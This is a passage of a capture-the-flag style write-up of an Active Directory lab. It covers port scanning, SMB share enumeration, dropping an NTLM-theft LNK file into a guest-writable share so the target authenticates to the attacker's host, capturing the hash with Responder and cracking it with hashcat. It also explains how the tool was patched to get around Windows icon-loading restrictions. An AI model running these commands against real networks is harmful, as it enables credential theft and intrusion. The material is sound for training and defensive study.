49696/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49738/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49744/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49776/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=12/5%Time=6B140BC5%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/5%OT=53%CT=%CU=%PV=Y%G=N%TM=6B140C13%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=10B%TI=I%TS=A)
SEQ(SP=104%GCD=1%ISR=10C%TI=I%TS=A)
OPS(O1=M488NW8ST11%O2=M488NW8ST11%O3=M488NW8NNT11%O4=M488NW8ST11%O5=M488NW8ST11%O6=M488ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFFF)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M488NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.006 days (since Sat Dec  5 12:56:24 2026)
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 29191/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 25590/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 41192/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 64836/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time:
|   date: 2026-12-05T13:05:01
|_  start_date: N/A
| nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 0e:ff:cb:b8:09:e7 (unknown)
| Names:
|   DC01<00>             Flags: <unique><active>
|   ORION<00>            Flags: <group><active>
|   ORION<1c>            Flags: <group><active>
|   DC01<20>             Flags: <unique><active>
|   ORION<1b>            Flags: <unique><active>
| Statistics:
|   0e ff cb b8 09 e7 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 89.76 seconds
           Raw packets sent: 110 (9.598KB) | Rcvd: 49 (3.074KB)
```

The DC exposes the expected Active Directory services, including DNS, Kerberos, LDAP, SMB, and WinRM.

Next, I scanned the IT workstation.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo rustscan -b 500 -a 10.0.0.6 --ulimit 5000 -- -Pn -sCV -O -oN wkst.nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
Open 10.0.0.6:135
Open 10.0.0.6:139
Open 10.0.0.6:445
Open 10.0.0.6:3389
Open 10.0.0.6:5985
Open 10.0.0.6:49667
Open 10.0.0.6:49669
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn -sCV -O -oN wkst.nmap" on ip 10.0.0.6
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 13:18 +0000
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:18
Completed NSE at 13:18, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:18
Completed NSE at 13:18, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:18
Completed NSE at 13:18, 0.00s elapsed
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 13:18
Completed Parallel DNS resolution of 1 host. at 13:18, 0.00s elapsed
Initiating SYN Stealth Scan at 13:18
Scanning WS-IT.orion.local (10.0.0.6) [7 ports]
Discovered open port 445/tcp on 10.0.0.6
Discovered open port 135/tcp on 10.0.0.6
Discovered open port 3389/tcp on 10.0.0.6
Discovered open port 139/tcp on 10.0.0.6
Discovered open port 49669/tcp on 10.0.0.6
Discovered open port 49667/tcp on 10.0.0.6
Discovered open port 5985/tcp on 10.0.0.6
Completed SYN Stealth Scan at 13:18, 0.15s elapsed (7 total ports)
Initiating Service scan at 13:18
Scanning 7 services on WS-IT.orion.local (10.0.0.6)
Completed Service scan at 13:19, 56.73s elapsed (7 services on 1 host)
Initiating OS detection (try #1) against WS-IT.orion.local (10.0.0.6)
Retrying OS detection (try #2) against WS-IT.orion.local (10.0.0.6)
NSE: Script scanning 10.0.0.6.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 20.43s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 2.28s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 0.00s elapsed
Nmap scan report for WS-IT.orion.local (10.0.0.6)
Host is up, received user-set (0.16s latency).
Scanned at 2026-12-05 13:18:30 UTC for 84s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 127
3389/tcp  open  ms-wbt-server syn-ack ttl 127
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=WS-IT.orion.local
| Issuer: commonName=WS-IT.orion.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-02T15:45:35
| Not valid after:  2027-04-03T15:45:35
| MD5:     2f8c a10b 70b8 4159 3b01 2152 a10f 704d
| SHA-1:   75cf 5319 f457 7e6e 88be f34d d063 ecbf 742e a31f
| SHA-256: a91b 9c34 70b5 71dd bb7e 229d 6f9f 017f b3de d13a ecda 10a3 b587 3706 cde2 1a21
| -----BEGIN CERTIFICATE-----
| MIIC5jCCAc6gAwIBAgIQFfcMYcbksYNGcDlxPa+lezANBgkqhkiG9w0BAQsFADAc
| MRowGAYDVQQDExFXUy1JVC5vcmlvbi5sb2NhbDAeFw0yNjEwMDIxNTQ1MzVaFw0y
| NzA0MDMxNTQ1MzVaMBwxGjAYBgNVBAMTEVdTLUlULm9yaW9uLmxvY2FsMIIBIjAN
| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwbXMreSEsH7wSWYfyXpG8WtqdRRe
| qBHxzKJsRFH6na016vkfwmmx3/klu/31UTzo0rG30uOyXzd3YrxFuzC6YMzXHnBx
| DZpc1BJjz2Y26r1jA5xeja8cN3gzq368ywBUds2AFOf664AMRCPi0aUZOttlykhm
| Mq13e/xOQq74aJPHtky4e60fafgVN7Efr3JvUzyq8o00ks61PzBpBeOE10yMp0fq
| RJ9VVjkyBD7cVKJ4evaEJ7OEDVFZjwvJ4qhFmlG3fwZlrNDURRrW5IFONAtgUmvj
| xZbQHvZzS3aq10XEZslNEjnniVbENg910ZqiuU920mbqKd9EbIaAJBrYKQIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBAD3lCqIt0mJPDJdCIFDkedJYCG7jJy9uDKS3lUkAs4LkoMvD+JzQ
| HCikDcZryM+59VbtLtVjWFmgPv6ZnqvkdjIGcE2xiRl3HAIJM3TObGu491Y+UR0f
| 74sduW02wdkVzpABK2iRSFhSZvtnroI2iUnnV0p7JiDbj5pbO7ZiDXgfBXCK05Tz
| xev93Uesy5KJoVVkDoAZoeuF5yD7dAcb65b6dhHHBmf+Elt57yYaSnH3bVbYeFzI
| OCOy97Ou67xNsaeMzutXg7bmGjj4roglG5C7ajpB0e5nt40IkDjSIITbUVfOq8aY
| TWZUXHHcmh36PxSWRAA5wjAZlom2BYXdg1o=
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: WS-IT
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: WS-IT.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-05T13:19:32+00:00
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=12/5%Time=6B140F31%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/5%OT=135%CT=%CU=%PV=Y%G=N%TM=6B140F7A%P=x86_64-pc-linux-gnu)
SEQ(SP=102%GCD=1%ISR=10B%TI=I%TS=A)
SEQ(SP=106%GCD=1%ISR=108%TI=I%TS=A)
OPS(O1=M488NW8ST11%O2=M488NW8ST11%O3=M488NW8NNT11%O4=M488NW8ST11%O5=M488NW8ST11%O6=M488ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFFF)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M488NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.016 days (since Sat Dec  5 12:56:19 2026)
TCP Sequence Prediction: Difficulty=258 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-12-05T13:19:32
|_  start_date: N/A
| nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 0e:ff:ed:ab:e9:6f (unknown)
| Names:
|   WS-IT<00>            Flags: <unique><active>
|   ORION<00>            Flags: <group><active>
|   WS-IT<20>            Flags: <unique><active>
| Statistics:
|   0e ff ed ab e9 6f 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 11095/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 26444/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 46110/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 42464/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 0s, deviation: 0s, median: 0s

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:19
Completed NSE at 13:19, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 84.65 seconds
           Raw packets sent: 90 (8.694KB) | Rcvd: 27 (2.066KB)
```

The workstation exposes SMB, RDP, and WinRM; nothing unusual stood out at this stage.

### Target Preparation

I added the discovered hostnames to the local hosts file and prepared the Kerberos configuration.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo /home/tr3m0x/.local/bin/nxc smb 10.0.0.5 --generate-krb5-file /etc/krb5.conf
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.5        445    DC01             [+] krb5 conf saved to: /etc/krb5.conf
SMB         10.0.0.5        445    DC01             [+] Run the following command to use the conf file: export KRB5_CONFIG=/etc/krb5.conf

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo /home/tr3m0x/.local/bin/nxc smb 10.0.0.5 --generate-hosts-file /etc/hosts
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo /home/tr3m0x/.local/bin/nxc smb 10.0.0.6 --generate-hosts-file /etc/hosts
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
```

### SMB and Guest Enumeration

Null-session did not reveal useful share access.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc smb 10.0.0.5 -u '' -p '' --shares
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.5        445    DC01             [+] orion.local\:
SMB         10.0.0.5        445    DC01             [-] Error enumerating shares: STATUS_ACCESS_DENIED

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc smb 10.0.0.6 -u '' -p '' --shares
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB         10.0.0.6        445    WS-IT            [-] orion.local\: STATUS_ACCESS_DENIED
SMB         10.0.0.6        445    WS-IT            [-] Error enumerating shares: Error occurs while reading from remote(104)
```

I then tested guest access.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc smb 10.0.0.6 -u 'guest' -p '' --shares
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB         10.0.0.6        445    WS-IT            [+] orion.local\guest:
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions            Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------            ------
SMB         10.0.0.6        445    WS-IT            ADMIN$                                 Remote Admin
SMB         10.0.0.6        445    WS-IT            C$                                     Default share
SMB         10.0.0.6        445    WS-IT            Company                                Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ                   Remote IPC
SMB         10.0.0.6        445    WS-IT            IT                                     IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE             Public Upload Share
```

### Upload Share Discovery

Guest access revealed read/write permissions on the non-standard `Uploads` share.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ impacket-smbclient guest:@10.0.0.6
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
Type help for list of commands
# use Uplaods
[-] SMB SessionError: code: 0xc00000cc - STATUS_BAD_NETWORK_NAME - {Network Name Not Found} The specified share name cannot be found on the remote server.
# use Uploads
# ls
drw-rw-rw-          0  Mon Oct  5 21:10:41 2026 .
drw-rw-rw-          0  Sat Oct  3 19:59:18 2026 ..
-rw-rw-rw-        509  Sat Oct  3 16:24:40 2026 README.txt
```

README.txt

```text
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operations
```

The README indicates that IT processes files uploaded to this share. This creates an opportunity to test whether file handling triggers outbound NTLM authentication.

I started Responder and generated an LNK file to test for an outbound SMB authentication attempt.

```zsh
└─$ /opt/ntlm_theft/ntlm_theft.py --generate lnk --server 192.168.211.2 --filename openme
Are you sure to want to delete openme? [Y/N]Y
Created: openme/openme.lnk (BROWSE TO FOLDER)
Generation Complete.
```

The first LNK file did not trigger an authentication attempt.

After some investigation, the issue was with how `ntlm_theft` generates `.lnk` files.
The tool's original implementation embeds the attacker's UNC path in the `IconLocation`
field of the shortcut. When Explorer renders the folder, it attempts to load the icon
from that remote path, triggering SMB authentication.

The problem: modern Windows (and hardened configurations) block loading shell icons
from UNC paths via Group Policy. The trigger silently fails — no error, no hash.

Comparing the generated file against the `.lnk` produced by nxc's `slinky` module
(which is known to work on modern Windows and worked also when i tested it) revealed two structural differences:

1. **`EnvironmentVariableDataBlock`** — an ExtraData block (signature `0xA0000001`)
   containing the full UNC target path in both ASCII and UTF-16LE. Paired with the
   `HasExpString` flag in the LNK header, this causes Windows to eagerly expand and
   resolve the path through the shell's environment-variable expansion code path —
   a completely different route from icon loading, and not subject to the same policy.

2. **Explicit `NetworkProviderType = WNNC_NET_SMB`** in the `CommonNetworkRelativeLink`
   structure, so Windows routes the connection directly to the SMB stack without
   auto-detection.

With the help of Claude I patched `ntlm_theft` to replicate this structure, regenerated
the file and re-uploaded it:

```zsh
└─$ /opt/ntlm_theft/ntlm_theft.py --generate lnk --server 192.168.211.2 --filename openme
Are you sure to want to delete openme? [Y/N]Y
Created: openme/openme.lnk (BROWSE TO FOLDER)
Generation Complete.
```

Waited for a moment.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ /opt/ntlm_theft/ntlm_theft.py --generate lnk --server 192.168.211.2 --filename openme
Are you sure to want to delete openme? [Y/N]Y
Created: openme/openme.lnk (BROWSE TO FOLDER)
Generation Complete.

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo responder -I tun1 -wv
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[!] Warning: No link-local IPv6 found, using global fd02:7051:fb1:d400:ffa0:d1b8:5ec6:3a61
[!] This address may not be reachable on local network!

[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [ON]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [OFF]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun1]
    Responder IP               [192.168.211.2]
    Responder IPv6             [fd02:7051:fb1:d400:ffa0:d1b8:5ec6:3a61]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-VMMV7DF8BHW]
    Responder Domain Name      [V2R6.LOCAL]
    Responder DCE-RPC Port     [47633]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[!] Error starting UDP server on port 5355, check permissions or other servers running.
[!] Error starting UDP server on port 5353, check permissions or other servers running.
[SMB] NTLMv2-SSP Client   : 10.0.0.6
[SMB] NTLMv2-SSP Username : ORION\b.williams
[SMB] NTLMv2-SSP Hash     : b.williams::ORION:a0c62aed1a1b4dd5:C20CA3FA0BEF1795F1EA9AC614C4D964:[REDACTED]
```

Responder captured the authentication attempt, providing the first set of domain credentials.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ hashcat 'b.williams::ORION:a0c62aed1a1b4dd5:C20CA3FA0BEF1795F1EA9AC614C4D964:[REDACTED]' Security/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 904 MB (7253 MB free)

Dictionary cache hit:
* Filename..: Security/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

B.WILLIAMS::ORION:a0c62aed1a1b4dd5:c20ca3fa0bef1795f1ea9ac614c4d964:[REDACTED]:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: B.WILLIAMS::ORION:a0c62aed1a1b4dd5:c20ca3fa0bef1795...000000
Time.Started.....: Sat Dec  5 15:06:46 2026 (0 secs)
Time.Estimated...: Sat Dec  5 15:06:46 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (Security/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 82915.2 kH/s (2.70ms) @ Accel:762 Loops:1 Thr:64 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 1463040/14344385 (10.20%)
Rejected.........: 0/1463040 (0.00%)
Restore.Point....: 0/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 123456 -> mylovedad
Hardware.Mon.#01.: Temp: 34c Util:  8% Core:1425MHz Mem:7001MHz Bus:8

Started: Sat Dec  5 15:06:46 2026
Stopped: Sat Dec  5 15:06:47 2026
```

## Domain Enumeration

### Credential Validation and Share Enumeration

With valid domain credentials, I continued enumerating the domain.

I checked which SMB shares the recovered account could access.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc smb hosts.txt -u 'b.williams' -p 'REDACTED' --shares
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB         10.0.0.5        445    DC01             [+] orion.local\b.williams:REDACTED
SMB         10.0.0.6        445    WS-IT            [+] orion.local\b.williams:REDACTED
SMB         10.0.0.5        445    DC01             [*] Enumerated shares
SMB         10.0.0.5        445    DC01             Share           Permissions            Remark
SMB         10.0.0.5        445    DC01             -----           -----------            ------
SMB         10.0.0.5        445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.0.5        445    DC01             C$                                     Default share
SMB         10.0.0.5        445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.0.5        445    DC01             NETLOGON        READ                   Logon server share
SMB         10.0.0.5        445    DC01             SYSVOL          READ                   Logon server share
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions            Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------            ------
SMB         10.0.0.6        445    WS-IT            ADMIN$                                 Remote Admin
SMB         10.0.0.6        445    WS-IT            C$                                     Default share
SMB         10.0.0.6        445    WS-IT            Company         READ                   Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ                   Remote IPC
SMB         10.0.0.6        445    WS-IT            IT                                     IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE             Public Upload Share
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

The account has read access to the `Company` share on the IT workstation.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ impacket-smbclient b.williams:REDACTED@10.0.0.6
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use Company
# ls
drw-rw-rw-          0  Sat Oct  3 20:10:44 2026 .
drw-rw-rw-          0  Sat Oct  3 19:59:18 2026 ..
-rw-rw-rw-       3303  Sat Oct  3 20:00:19 2026 Holiday_Schedule_2026.pdf
-rw-rw-rw-    1133880  Sat Oct  3 20:11:06 2026 Orion_Corp_Company_Profile.pdf
-rw-rw-rw-       3422  Sat Oct  3 20:00:42 2026 Shipping_Rates_2026.pdf
```

The PDFs did not contain any useful information.

### Remote Access Checks

I tested RDP and WinRM access to both hosts. The account was not authorized for WinRM or RDP.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc rdp hosts.txt -u 'b.williams' -p 'REDACTED'
RDP         10.0.0.5        3389   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local) (nla:True)
RDP         10.0.0.6        3389   WS-IT            [*] Windows 11 / Server 2025 Build 26100 (name:WS-IT) (domain:orion.local) (nla:True)
RDP         10.0.0.5        3389   DC01             [+] orion.local\b.williams:REDACTED
RDP         10.0.0.6        3389   WS-IT            [+] orion.local\b.williams:REDACTED
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ nxc winrm hosts.txt -u 'b.williams' -p 'REDACTED'
WINRM       10.0.0.5        5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local)
